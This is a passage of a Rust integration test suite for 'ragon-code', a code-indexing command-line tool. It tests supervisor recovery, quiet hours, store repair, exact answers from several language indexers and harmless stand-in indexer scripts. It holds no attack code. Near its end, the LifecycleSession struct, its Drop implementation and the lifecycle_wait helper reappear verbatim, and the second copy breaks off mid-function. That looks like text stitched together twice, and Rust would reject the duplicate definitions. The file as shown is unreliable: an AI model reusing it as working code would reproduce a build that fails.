            "no {indexer} run ended well:\n{out}{}",
            self.log()
        );
        assert!(
            self.asked
                .lock()
                .unwrap()
                .iter()
                .any(|l| l.starts_with("GET /metrics ")),
            "the model server was not asked first"
        );
        // Admission and the scopes were the private manager's (tracker #4086).
        assert!(
            self.manager.runtime().join("ragon-index").is_dir(),
            "the run's admission locks are not in the test's own runtime directory"
        );
        let limit = self
            .manager
            .systemctl(&["show", "ragon-index.slice", "-p", "MemoryMax", "--value"])
            .output()
            .unwrap();
        let limit = String::from_utf8_lossy(&limit.stdout);
        assert!(
            limit.trim().parse::<u64>().is_ok(),
            "the run's slice is not the test's own manager's: MemoryMax={limit}"
        );
        out
    }

    /// `ragon-code <query> <name>` has the row `row` (`<tag> <path>:<line>`).
    fn answers(&self, query: &str, name: &str, row: &str) {
        let out = self.run(&[query, name]);
        assert!(
            out.lines()
                .any(|l| l == row || l.starts_with(&format!("{row} "))),
            "no `{row}` in `{query} {name}`:\n{out}"
        );
    }
}

#[test]
#[cfg(target_os = "linux")]
fn index_wait_exits_unsuccessfully_when_the_graph_publisher_fails() {
    use std::os::unix::fs::PermissionsExt;

    let cli = Cli::new().expect("requires bwrap and a private systemd user manager");
    cli.write("module.py", "def area(r): return r * r\n");
    git_repo(&cli.repo);
    let tools = cli.dir.path().join("tools");
    std::fs::create_dir(&tools).unwrap();
    let publisher = tools.join("codebase-memory-mcp");
    std::fs::write(
        &publisher,
        r#"#!/bin/sh
printf '%s\n' '{"status":"persist_failed"}'
exit 1
"#,
    )
    .unwrap();
    std::fs::set_permissions(&publisher, std::fs::Permissions::from_mode(0o700)).unwrap();

    let result = cli
        .command_with(&["index", "--wait"], &[("RAGON_CODE_TOOLS_DIR", tools)])
        .output()
        .unwrap();
    let out = String::from_utf8_lossy(&result.stdout);
    let err = String::from_utf8_lossy(&result.stderr);
    let log = cli.log();
    assert!(log.contains("persist_failed"), "{out}{err}{log}");
    assert!(
        out.contains("codebase-memory: failed: exit 1"),
        "{out}{err}"
    );
    assert_eq!(result.status.code(), Some(1), "{out}{err}");
}

/// Owns the sentinel and the private manager's session command for a lifecycle case.
#[cfg(target_os = "linux")]
struct LifecycleSession {
    parent: std::process::Child,
    session: std::process::Child,
}

#[cfg(target_os = "linux")]
impl LifecycleSession {
    fn start(cli: &Cli, extra: &[(&str, PathBuf)]) -> Self {
        let mut parent = Command::new("sleep").arg("300").spawn().unwrap();
        let pid = parent.id().to_string();
        let session = cli
            .command_with(&["session", "--parent-pid", &pid], extra)
            .spawn();
        let session = session.unwrap_or_else(|error| {
            let _ = parent.kill();
            let _ = parent.wait();
            panic!("start fixture session: {error}");
        });
        Self { parent, session }
    }
}

#[cfg(target_os = "linux")]
impl Drop for LifecycleSession {
    fn drop(&mut self) {
        let _ = self.parent.kill();
        let _ = self.parent.wait();
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        while self.session.try_wait().is_ok_and(|status| status.is_none()) {
            if std::time::Instant::now() >= deadline {
                let _ = self.session.kill();
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(100));
        }
        let _ = self.session.wait();
    }
}

#[cfg(target_os = "linux")]
fn lifecycle_wait(seconds: u64, mut done: impl FnMut() -> bool) -> bool {
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(seconds);
    while !done() {
        if std::time::Instant::now() >= deadline {
            return false;
        }
        std::thread::sleep(std::time::Duration::from_millis(200));
    }
    true
}

/// Runs a lifecycle case that fails on a fault still in the product. It must fail with exactly
/// `expected`: another failure, or none, is red. The fix removes this call and keeps the case.
/// Not `#[should_panic]`: that is also red where the tools are missing and the case is skipped.
#[cfg(target_os = "linux")]
fn known_fault(expected: &str, case: impl FnOnce()) {
    let Err(panic) = std::panic::catch_unwind(std::panic::AssertUnwindSafe(case)) else {
        panic!("the fault is gone, remove its known_fault(): {expected}");
    };
    let text = panic
        .downcast_ref::<String>()
        .map(String::as_str)
        .or_else(|| panic.downcast_ref::<&str>().copied())
        .unwrap_or_default();
    assert!(text.contains(expected), "not `{expected}`: {text}");
    eprintln!("KNOWN-FAULT {expected}");
}

#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_reopens_after_the_fixture_supervisor_is_killed() {
    let _env = env();
    if plan::Tools::find().codebase_memory.is_none() {
        missing("codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    cli.write("geom.c", "int square(int x) { return x * x; }\n");
    let repo = git_repo(&cli.repo);
    let running = repo.state_dir().join("code_index.running");
    cli.model_state
        .store(1, std::sync::atomic::Ordering::Relaxed);
    let first = LifecycleSession::start(&cli, &[]);
    let mut pid: libc::pid_t = 0;
    assert!(
        lifecycle_wait(20, || {
            pid = std::fs::read_to_string(&running)
                .ok()
                .and_then(|value| value.parse().ok())
                .unwrap_or_default();
            pid > 1
        }),
        "no supervisor PID: {}",
        cli.log()
    );
    // The marker started empty. Check that the PID is the router's supervisor
    // inside this exact fixture before signalling it.
    let proc = PathBuf::from(format!("/proc/{pid}"));
    assert_eq!(
        std::fs::read_link(proc.join("exe")).unwrap(),
        Path::new(env!("CARGO_BIN_EXE_ragon-code"))
            .canonicalize()
            .unwrap()
    );
    assert_eq!(
        std::fs::read_link(proc.join("cwd")).unwrap(),
        cli.repo.canonicalize().unwrap()
    );
    assert!(std::fs::read(proc.join("cmdline"))
        .unwrap()
        .split(|byte| *byte == 0)
        .any(|arg| arg == b"supervise"));
    // SAFETY: this PID came from the private fixture and was verified above.
    assert_eq!(unsafe { libc::kill(pid, libc::SIGKILL) }, 0);
    drop(first);
    assert!(
        running.is_file(),
        "fixture did not leave the abrupt-loss marker"
    );
    cli.model_state
        .store(0, std::sync::atomic::Ordering::Relaxed);
    let _second = LifecycleSession::start(&cli, &[]);
    assert!(
        lifecycle_wait(25, || {
            let out = cli.command(&["def", "square"]).output().unwrap();
            out.status.success()
                && String::from_utf8_lossy(&out.stdout).contains("heuristic geom.c:1")
        }),
        "#7163 C13: reopening did not recover: {}",
        cli.log()
    );
    assert!(
        lifecycle_wait(5, || !running.exists()),
        "new supervisor did not clean its marker"
    );
}

#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_telemetry_reports_supervisor_failure_before_execution() {
    let _env = env();
    if plan::Tools::find().codebase_memory.is_none() {
        missing("codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    known_fault(
        "#7163 C12: early supervisor failure looks like progress",
        || {
            cli.write("geom.c", "int square(int x) { return x * x; }\n");
            let repo = git_repo(&cli.repo);
            std::fs::create_dir_all(repo.state_dir().join("supervisor.lock")).unwrap();
            let codex = cli.home.join(".ragon");
            std::fs::create_dir_all(&codex).unwrap();
            std::fs::write(codex.join("config.toml"), "[features]\ntelemetry = true\n").unwrap();
            let _session = LifecycleSession::start(&cli, &[]);
            assert!(lifecycle_wait(12, || cli
                .asked
                .lock()
                .unwrap()
                .iter()
                .any(|line| line.starts_with("GET /metrics "))));
            let building = repo.state_dir().join("code_index.building");
            let reported = lifecycle_wait(6, || !building.exists() && cli.log().contains("failed"));
            let log = cli.log();
            assert!(
                !log.contains(&cli.repo.to_string_lossy()[..]) && !log.contains("int square"),
                "{log}"
            );
            assert!(
                reported && !repo.state_dir().join("code_index.running").exists(),
                "#7163 C12: early supervisor failure looks like progress: {log}"
            );
        },
    );
}

#[cfg(target_os = "linux")]
fn lifecycle_rust_project(cli: &Cli) {
    cli.write(
        "Cargo.toml",
        "[package]\nname = \"geo\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    cli.write(
        "Cargo.lock",
        "version = 3\n[[package]]\nname = \"geo\"\nversion = \"0.1.0\"\n",
    );
    cli.write("src/lib.rs", "pub fn retired_projection() -> i32 { 1 }\n");
    cli.trust();
}

#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_same_commit_rebuilds_an_old_exact_store_layout() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.rust_analyzer.is_none() || tools.scip.is_none() || tools.codebase_memory.is_none() {
        missing("rust-analyzer, scip or codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    known_fault(
        "#7163 C14: ordinary session did not rebuild the incompatible store at the same commit",
        || {
            lifecycle_rust_project(&cli);
            cli.index(&["--exact"], "rust-analyzer");
            cli.answers("def", "retired_projection", "exact src/lib.rs:1");
            let scip = cli.repo.join(".dreamference/scip");
            let previous = ragon_code::manifest::Manifest::load(&scip)
                .runs
                .into_values()
                .find(|entry| entry.indexer == "rust-analyzer")
                .unwrap();
            // Model an older converter layout: the base SCIP tables and an unchanged
            // commit are present, but not the current reader's post-processing tables.
            rusqlite::Connection::open(scip.join(&previous.store))
        .unwrap()
        .execute_batch(
            "DROP TABLE ragon_names; DROP TABLE ragon_relationships; DROP TABLE ragon_meta;",
        )
        .unwrap();
            let query = || cli.run(&["def", "retired_projection"]);
            let old = query();
            assert!(
                old.contains("has not been post-processed") && !old.contains("exact src/lib.rs:1"),
                "{old}"
            );
            assert_eq!(
                previous.commit.as_deref(),
                Some(common::git(&cli.repo, &["rev-parse", "HEAD"]).as_str())
            );
            let _session = LifecycleSession::start(&cli, &[]);
            assert!(
        lifecycle_wait(25, || query().contains("exact src/lib.rs:1")),
        "#7163 C14: ordinary session did not rebuild the incompatible store at the same commit: {}",
        cli.log()
    );
        },
    );
}

#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_stopped_model_refreshes_a_live_sessions_exact_store() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.rust_analyzer.is_none() || tools.scip.is_none() || tools.codebase_memory.is_none() {
        missing("rust-analyzer, scip or codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    refreshes_after_the_model_stops(&cli, false);
}

/// The same, while the user keeps asking for the changed symbol (tracker #7223).
#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_stopped_model_refreshes_while_queries_keep_coming() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.rust_analyzer.is_none() || tools.scip.is_none() || tools.codebase_memory.is_none() {
        missing("rust-analyzer, scip or codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    known_fault("#7223: no exact refresh while queries keep coming", || {
        refreshes_after_the_model_stops(&cli, true)
    });
}

#[cfg(target_os = "linux")]
fn refreshes_after_the_model_stops(cli: &Cli, keep_asking: bool) {
    use std::os::unix::fs::PermissionsExt;
    use std::sync::atomic::Ordering;
    lifecycle_rust_project(cli);
    cli.index(&["--exact"], "rust-analyzer");
    cli.answers("def", "retired_projection", "exact src/lib.rs:1");
    let config = cli.home.join(".config/dreamference/config.toml");
    std::fs::create_dir_all(config.parent().unwrap()).unwrap();
    std::fs::write(config, "code_index_min_interval_s = 0\n").unwrap();
    // The test changes only its fake metrics endpoint and its own container listing.
    let bins = cli.dir.path().join("probe-bin");
    std::fs::create_dir(&bins).unwrap();
    let docker = bins.join("docker");
    std::fs::write(&docker, "#!/bin/sh\nexit 0\n").unwrap();
    std::fs::set_permissions(&docker, std::fs::Permissions::from_mode(0o755)).unwrap();
    let path = std::env::join_paths(
        std::iter::once(bins).chain(std::env::split_paths(&std::env::var_os("PATH").unwrap())),
    )
    .unwrap();
    let running = cli.repo.join(".dreamference/code_index.running");
    cli.model_state.store(1, Ordering::Relaxed);
    let _session = LifecycleSession::start(cli, &[("PATH", path.into())]);
    assert!(
        lifecycle_wait(20, || running.is_file()),
        "no first session run: {}",
        cli.log()
    );
    cli.model_state.store(0, Ordering::Relaxed);
    assert!(
        lifecycle_wait(20, || !running.exists()),
        "first run did not end: {}",
        cli.log()
    );

    cli.model_state.store(1, Ordering::Relaxed);
    cli.write("src/lib.rs", "pub fn current_projection() -> i32 { 2 }\n");
    common::git(&cli.repo, &["add", "src/lib.rs"]);
    common::git(&cli.repo, &["commit", "-qm", "rename symbol"]);
    let exact = |name| cli.command(&["def", name]).output().unwrap();
    let has_exact = |output: &std::process::Output| {
        output.status.success()
            && String::from_utf8_lossy(&output.stdout).contains("exact src/lib.rs:1")
    };
    assert!(
        !has_exact(&exact("current_projection")),
        "exact refresh ran while busy"
    );
    let head = common::git(&cli.repo, &["rev-parse", "HEAD"]);
    let scip = cli.repo.join(".dreamference/scip");
    let refreshed = || {
        ragon_code::manifest::Manifest::load(&scip)
            .runs
            .values()
            .any(|entry| {
                entry.indexer == "rust-analyzer" && entry.commit.as_deref() == Some(head.as_str())
            })
    };
    cli.model_state.store(2, Ordering::Relaxed);
    // A query over a changed file asks the session for a run of its own, so the quiet case only
    // watches the manifest. The session asks the server every 30 s and believes it stopped the
    // second time.
    assert!(
        lifecycle_wait(120, || {
            if keep_asking {
                exact("current_projection");
            }
            refreshed()
        }),
        "{}: {}",
        if keep_asking {
            "#7223: no exact refresh while queries keep coming"
        } else {
            "#7163 C10: no exact refresh after the stopped transition"
        },
        cli.log()
    );
    let current = exact("current_projection");
    assert!(has_exact(&current), "{current:?}");
    assert!(
        !has_exact(&exact("retired_projection")),
        "the old exact definition survived"
    );
}

/// Wait for the session's first graph, while keeping the parent PID under this fixture's control.
#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_session_publishes_the_first_graph_after_quiet_hours() {
    let _env = env();
    if plan::Tools::find().codebase_memory.is_none() {
        missing("codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    known_fault(
        "#7163 C17: the deferred index did not explain quiet hours",
        || {
            cli.write("geom.c", "int square(int x) { return x * x; }\n");
            let repo = git_repo(&cli.repo);
            let config = cli.home.join(".config/dreamference/config.toml");
            std::fs::create_dir_all(config.parent().unwrap()).unwrap();
            // Open a three-minute quiet period beginning in the current UTC minute.
            let minute = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_secs()
                / 60
                % 1440;
            let clock = |minute| format!("{:02}:{:02}", minute / 60, minute % 60);
            std::fs::write(
                &config,
                format!(
                    "[background]\nquiet_hours = '{}'\n",
                    format_args!("{}-{}", clock(minute), clock((minute + 3) % 1440))
                ),
            )
            .unwrap();

            let _session = LifecycleSession::start(&cli, &[]);
            let marker = repo.state_dir().join("session.lock");
            assert!(
                lifecycle_wait(20, || marker.is_file()),
                "the session never took its lock"
            );
            let during_quiet = cli.command(&["def", "square"]).output().unwrap();
            let running = repo.state_dir().join("code_index.running").exists();
            std::fs::remove_file(config).unwrap();
            assert!(
                lifecycle_wait(30, || {
                    let out = cli.command(&["def", "square"]).output().unwrap();
                    out.status.success()
                        && String::from_utf8_lossy(&out.stdout).contains("heuristic geom.c:1")
                }),
                "the first graph was never published: {}",
                cli.log()
            );

            assert!(
                !running && !during_quiet.status.success(),
                "index started in quiet hours"
            );
            let deferred = String::from_utf8_lossy(&during_quiet.stdout);
            assert!(
                deferred.contains("quiet hours"),
                "#7163 C17: the deferred index did not explain quiet hours: {deferred}"
            );
        },
    );
}

#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_start_failure_does_not_leave_a_building_marker() {
    let _env = env();
    if plan::Tools::find().codebase_memory.is_none() {
        missing("codebase-memory");
        return;
    }
    known_fault(
        "#7163 C02: failed session start left a building marker",
        || {
            let f = common::fixture();
            std::fs::remove_dir_all(f.repo.scip_dir()).unwrap();
            std::fs::remove_file(&f.graph_db).unwrap();
            std::fs::create_dir_all(f.home.join(".local/state/dreamference/logs/code-index.log"))
                .unwrap();
            let tools = ragon_code::paths::install_bin_dir();
            let out = f
                .command(&["session"])
                .env("RAGON_CODE_TOOLS_DIR", tools)
                .env_remove("XDG_STATE_HOME")
                .output()
                .unwrap();
            let diagnostic = String::from_utf8_lossy(&out.stderr);
            assert!(
                !out.status.success() && diagnostic.contains("directory"),
                "{diagnostic}"
            );
            assert!(
                !f.repo.state_dir().join("code_index.building").exists(),
                "#7163 C02: failed session start left a building marker: {diagnostic}"
            );
        },
    );
}

#[test]
#[cfg(target_os = "linux")]
fn index_lifecycle_index_wait_repairs_damaged_graph_store_and_manifest() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.codebase_memory.is_none() || tools.scip_python.is_none() || tools.scip.is_none() {
        missing("codebase-memory, scip-python or scip");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    cli.write("pkg/__init__.py", "def area(r): return 3 * r * r\n");
    cli.write("geom.c", "int square(int x) { return x * x; }\n");
    cli.index(&[], "scip-python");
    cli.answers("def", "square", "heuristic geom.c:1");
    cli.answers("def", "area", "exact pkg/__init__.py:1");

    let project = ragon_code::graph::project_name(&cli.repo.canonicalize().unwrap());
    let graph = cli
        .home
        .join(".cache/codebase-memory-mcp")
        .join(format!("{project}.db"));
    let scip = cli.repo.join(".dreamference/scip");
    let manifest = scip.join("manifest.json");
    let store = || {
        let entry = ragon_code::manifest::Manifest::load(&scip)
            .runs
            .into_values()
            .find(|entry| entry.indexer == "scip-python")
            .unwrap();
        assert!(!entry.store.is_empty());
        scip.join(entry.store)
    };

    for (layer, symbol, row) in [
        ("graph", "square", "heuristic geom.c:1"),
        ("store", "area", "exact pkg/__init__.py:1"),
        ("manifest", "area", "exact pkg/__init__.py:1"),
    ] {
        let damaged = match layer {
            "graph" => graph.clone(),
            "store" => store(),
            _ => manifest.clone(),
        };
        assert!(
            damaged.is_file(),
            "missing fixture artifact {}",
            damaged.display()
        );
        std::fs::write(&damaged, b"damaged index").unwrap();
        let broken = cli.command(&["def", symbol]).output().unwrap();
        assert!(
            !String::from_utf8_lossy(&broken.stdout).contains(row),
            "{broken:?}"
        );
        cli.run(&["index", "--wait"]);
        cli.answers("def", symbol, row);
    }
}

/// The whole-repository graph is built by the real codebase-memory, and answers come from the store
/// it wrote (tracker #3436). C has no exact indexer here, so nothing else can answer.
#[test]
#[cfg(target_os = "linux")]
fn index_builds_the_graph_that_def_and_search_answer_from() {
    let _env = env();
    if plan::Tools::find().codebase_memory.is_none() {
        missing("codebase-memory");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    cli.write(
        "geom.c",
        "int square(int x) {\n    return x * x;\n}\n\nint area(int r) {\n    return 3 * square(r);\n}\n",
    );
    cli.index(&[], "codebase-memory");
    cli.answers("def", "square", "heuristic geom.c:1");
    cli.answers("callers", "square", "heuristic geom.c:6");
    cli.answers("search", "area", "geom.c:5");
}

/// The real scip-python, from the command to an exact answer (tracker #3439).
#[test]
#[cfg(target_os = "linux")]
fn index_gives_exact_python_answers() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.scip_python.is_none() || tools.scip.is_none() {
        missing("scip-python or scip");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    cli.write("pkg/__init__.py", "def area(r):\n    return 3 * r * r\n");
    cli.write(
        "main.py",
        "from pkg import area\n\n\ndef report(r):\n    return area(r)\n",
    );
    cli.index(&[], "scip-python");
    cli.answers("def", "area", "exact pkg/__init__.py:1");
    cli.answers("refs", "area", "exact main.py:5");
}

/// `ragon-code index` as the user types it says why it indexes nothing, and `status` repeats it
/// (tracker #3424).
#[test]
#[cfg(target_os = "linux")]
fn index_refuses_a_repository_over_code_index_max_files() {
    let Some(cli) = Cli::new() else { return };
    cli.write("a.py", "def area(r):\n    return r\n");
    cli.write("dreamference.toml", "code_index_max_files = 1\n");
    git_repo(&cli.repo);
    let why = "repository: more than 1 files, never indexed";
    let out = cli.run(&["index", "--wait"]);
    assert!(out.contains(&format!("skipped: {why}")), "{out}");
    assert!(!out.contains("codebase-memory"), "{out}");
    let status = cli.run(&["status"]);
    assert!(status.contains(why), "{status}");
}

/// The real scip-typescript, from the command to an exact answer (tracker #3443).
#[test]
#[cfg(target_os = "linux")]
fn index_gives_exact_typescript_answers() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.scip_typescript.is_none() || tools.scip.is_none() {
        missing("scip-typescript or scip");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    cli.write(
        "web/package.json",
        "{\"name\":\"web\",\"version\":\"1.0.0\"}\n",
    );
    cli.write(
        "web/math.ts",
        "export function add(a: number, b: number): number {\n  return a + b;\n}\n",
    );
    cli.write(
        "web/index.ts",
        "import { add } from './math';\n\nexport const three = add(1, 2);\n",
    );
    cli.index(&[], "scip-typescript");
    cli.answers("def", "add", "exact web/math.ts:1");
    cli.answers("refs", "add", "exact web/index.ts:3");
}

/// The real rust-analyzer runs only with `--exact` in a trusted repository, and its answers are
/// exact (tracker #3446, and the Rust part of #3615).
#[test]
#[cfg(target_os = "linux")]
fn index_exact_gives_exact_rust_answers() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.rust_analyzer.is_none() || tools.scip.is_none() {
        missing("rust-analyzer or scip");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    cli.write(
        "Cargo.toml",
        "[package]\nname = \"geo\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    cli.write(
        "Cargo.lock",
        "version = 3\n\n[[package]]\nname = \"geo\"\nversion = \"0.1.0\"\n",
    );
    cli.write(
        "src/lib.rs",
        "pub fn square(x: f64) -> f64 {\n    x * x\n}\n\npub fn area(r: f64) -> f64 {\n    3.0 * square(r)\n}\n",
    );
    cli.trust();
    cli.index(&["--exact"], "rust-analyzer");
    cli.answers("def", "square", "exact src/lib.rs:1");
    cli.answers("refs", "square", "exact src/lib.rs:6");
}

/// The real scip-go, which runs on an explicit `index` (tracker #3452).
#[test]
#[cfg(target_os = "linux")]
fn index_gives_exact_go_answers() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.scip_go.is_none() || tools.scip.is_none() {
        missing("scip-go or a Go toolchain");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    copy_dir(&common::fixture_dir().join("langs/gogeom"), &cli.repo);
    cli.index(&[], "scip-go");
    cli.answers("def", "MakeDisk", "exact shapes/shapes.go:24");
}

/// The real scip-java, on `index --exact` in a trusted repository (tracker #3457).
#[test]
#[cfg(target_os = "linux")]
fn index_exact_gives_exact_java_answers() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.scip_java.is_none() || tools.scip.is_none() {
        missing("scip-java or a JDK 17");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    copy_dir(
        &common::fixture_dir().join("langs/javageom"),
        &cli.repo.join("jvm"),
    );
    cli.trust();
    cli.index(&["--exact"], "scip-java");
    cli.answers(
        "def",
        "makeDisk",
        "exact jvm/src/main/java/geom/Disk.java:12",
    );
    cli.answers(
        "refs",
        "makeDisk",
        "exact jvm/src/main/java/geom/Report.java:8",
    );
}

/// The real scip-dotnet, on `index --exact` in a trusted repository (tracker #3460).
#[test]
#[ignore = "bug #3966"]
#[cfg(target_os = "linux")]
fn index_exact_gives_exact_dotnet_answers() {
    let _env = env();
    let tools = plan::Tools::find();
    if tools.scip_dotnet.is_none() || tools.scip.is_none() {
        missing("scip-dotnet or a .NET SDK");
        return;
    }
    let Some(cli) = Cli::new() else { return };
    copy_dir(
        &common::fixture_dir().join("langs/dotnetgeom"),
        &cli.repo.join("net"),
    );
    cli.trust();
    cli.index(&["--exact"], "scip-dotnet");
    cli.answers("def", "MakeDisk", "exact net/Shapes.cs:37");
    cli.answers("refs", "MakeDisk", "exact net/Program.cs:7");
}

/// Stand-ins under `fake` for the indexers that run a project's build and what they need, and a
/// project for each in the repository.
#[cfg(target_os = "linux")]
fn executing_stand_ins(cli: &Cli, fake: &Path) {
    use std::os::unix::fs::PermissionsExt;
    let program = |rel: &str, name: &str| {
        let path = fake.join(rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(
            &path,
            format!("#!/bin/sh\necho \"stand-in {name} got: $*\"\nexit 7\n"),
        )
        .unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
    };
    program("tools/scip", "scip");
    program("tools/scip-java", "scip-java");
    program("indexers/java/bin/javac", "javac");
    program("indexers/dotnet/dotnet", "dotnet");
    // Restores succeed, so the shell goes on to `dotnet <scip-dotnet.dll> index`.
    std::fs::write(
        fake.join("indexers/dotnet/dotnet"),
        "#!/bin/sh\n[ \"$1\" = restore ] && exit 0\necho \"stand-in dotnet got: $*\"\nexit 7\n",
    )
    .unwrap();
    program("indexers/scip-dotnet/scip-dotnet.dll", "dll");
    program(
        "rustup/toolchains/1.95.0-stand-in/bin/rust-analyzer",
        "rust-analyzer",
    );
    program("rustup/toolchains/1.95.0-stand-in/bin/cargo", "cargo");
    cli.write(
        "rs/Cargo.toml",
        "[package]\nname = \"x\"\nversion = \"0.1.0\"\n",
    );
    cli.write("rs/src/lib.rs", "pub fn f() {}\n");
    cli.write("jvm/build.gradle", "apply plugin: 'java'\n");
    cli.write("jvm/src/main/java/A.java", "class A {}\n");
    cli.write("net/App.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\" />\n");
    cli.write("net/A.cs", "class A {}\n");
}

/// `index --exact --wait` with the stand-ins of `fake`; each of the three must have been started.
#[cfg(target_os = "linux")]
fn every_stand_in_runs(cli: &Cli, fake: &Path) {
    let out = cli
        .command_with(
            &["index", "--exact", "--wait"],
            &[
                ("RAGON_CODE_TOOLS_DIR", fake.join("tools")),
                ("RAGON_CODE_INDEXERS_DIR", fake.join("indexers")),
                ("RUSTUP_HOME", fake.join("rustup")),
            ],
        )
        .output()
        .unwrap();
    let said = format!(
        "{}{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr),
        cli.log()
    );
    for call in [
        "stand-in rust-analyzer got: scip ",
        "stand-in scip-java got: index ",
        "/scip-dotnet/scip-dotnet.dll index ",
    ] {
        assert!(cli.log().contains(call), "no `{call}`:\n{said}");
    }
}

/// A tools directory, an indexers directory and a `RUSTUP_HOME` reached through a link in their
/// path run as their real paths do (tracker #4049). The link is where the sandbox sees the
/// machine's own file system: not under a directory it replaces.
#[test]
#[cfg(target_os = "linux")]
fn indexers_reached_through_a_symlinked_directory_still_run() {
    let _env = env();
    let Some(cli) = Cli::new() else { return };
    let outside = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
    std::fs::create_dir(outside.path().join("disk")).unwrap();
    std::os::unix::fs::symlink(outside.path().join("disk"), outside.path().join("link")).unwrap();
    let fake = outside.path().join("link/fake");
    executing_stand_ins(&cli, &fake);
    cli.trust();
    git_repo(&cli.repo);
    every_stand_in_runs(&cli, &fake);
}

/// With `HOME` elsewhere than the account record says, `dotnet` still gets the account folder it
/// takes its named locks under (tracker #3966). The stand-in makes a folder there, as .NET does.
#[test]
#[cfg(target_os = "linux")]
fn dotnet_can_lock_under_the_account_home_when_home_is_elsewhere() {
    let _env = env();
    let Some(cli) = Cli::new() else { return };
    let fake = cli.dir.path().join("fake");
    executing_stand_ins(&cli, &fake);
    std::fs::write(
        fake.join("indexers/dotnet/dotnet"),
        "#!/bin/sh\n\
         account=$(getent passwd \"$(id -u)\" | cut -d: -f6)\n\
         mkdir -p \"$account/.dotnet/shm/ragon-test-4959-$$\" || exit 9\n\
         [ \"$1\" = restore ] && exit 0\n\
         echo \"stand-in dotnet got: $*\"\nexit 7\n",
    )
    .unwrap();
    cli.trust();
    git_repo(&cli.repo);
    every_stand_in_runs(&cli, &fake);
}

/// `index --exact` starts the three indexers that run the project's build, and `index` alone starts
/// none of them (tracker #3615). The indexers are stand-ins that say how they were called.
#[test]
#[cfg(target_os = "linux")]
fn index_runs_the_executing_indexers_only_with_exact() {
    let _env = env();
    let Some(cli) = Cli::new() else { return };
    let fake = cli.dir.path().join("fake");
    executing_stand_ins(&cli, &fake);
    cli.trust();
    git_repo(&cli.repo);
    let index = |args: &[&str], expected_code| {
        let out = cli
            .command_with(
                args,
                &[
                    ("RAGON_CODE_TOOLS_DIR", fake.join("tools")),
                    ("RAGON_CODE_INDEXERS_DIR", fake.join("indexers")),
                    ("RUSTUP_HOME", fake.join("rustup")),
                ],
            )
            .output()
            .unwrap();
        let text = String::from_utf8_lossy(&out.stdout).into_owned();
        assert!(
            out.status.code() == Some(expected_code),
            "{text}{}",
            String::from_utf8_lossy(&out.stderr)
        );
        text
    };
    let plain = index(&["index", "--wait"], 0);
    assert!(
        !cli.log().contains("stand-in"),
        "`index` without --exact ran an executing indexer:\n{plain}{}",
        cli.log()
    );
    let exact = index(&["index", "--exact", "--wait"], 1);
    let log = cli.log();
    for call in [
        "stand-in rust-analyzer got: scip ",
        "stand-in scip-java got: index ",
    ] {
        assert!(log.contains(call), "no `{call}`:\n{exact}{log}");
    }
    // The marker of the indexer itself, not of a restore.
    assert!(
        log.lines().any(|l| l.contains("stand-in dotnet got: ")
            && l.contains("/scip-dotnet/scip-dotnet.dll index ")),
        "scip-dotnet was not run:\n{exact}{log}"
    );
}

/// Owns the sentinel and the private manager's session command for a lifecycle case.
#[cfg(target_os = "linux")]
struct LifecycleSession {
    parent: std::process::Child,
    session: std::process::Child,
}

#[cfg(target_os = "linux")]
impl LifecycleSession {
    fn start(cli: &Cli, extra: &[(&str, PathBuf)]) -> Self {
        let mut parent = Command::new("sleep").arg("300").spawn().unwrap();
        let pid = parent.id().to_string();
        let session = cli
            .command_with(&["session", "--parent-pid", &pid], extra)
            .spawn();
        let session = session.unwrap_or_else(|error| {
            let _ = parent.kill();
            let _ = parent.wait();
            panic!("start fixture session: {error}");
        });
        Self { parent, session }
    }
}

#[cfg(target_os = "linux")]
impl Drop for LifecycleSession {
    fn drop(&mut self) {
        let _ = self.parent.kill();
        let _ = self.parent.wait();
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        while self.session.try_wait().is_ok_and(|status| status.is_none()) {
            if std::time::Instant::now() >= deadline {
                let _ = self.session.kill();
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(100));
        }
        let _ = self.session.wait();
    }
}

#[cfg(target_os = "linux")]
fn lifecycle_wait(seconds: u64, mut done: impl FnMut() -> bool) -> bool {
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(seconds);
    while !done() {
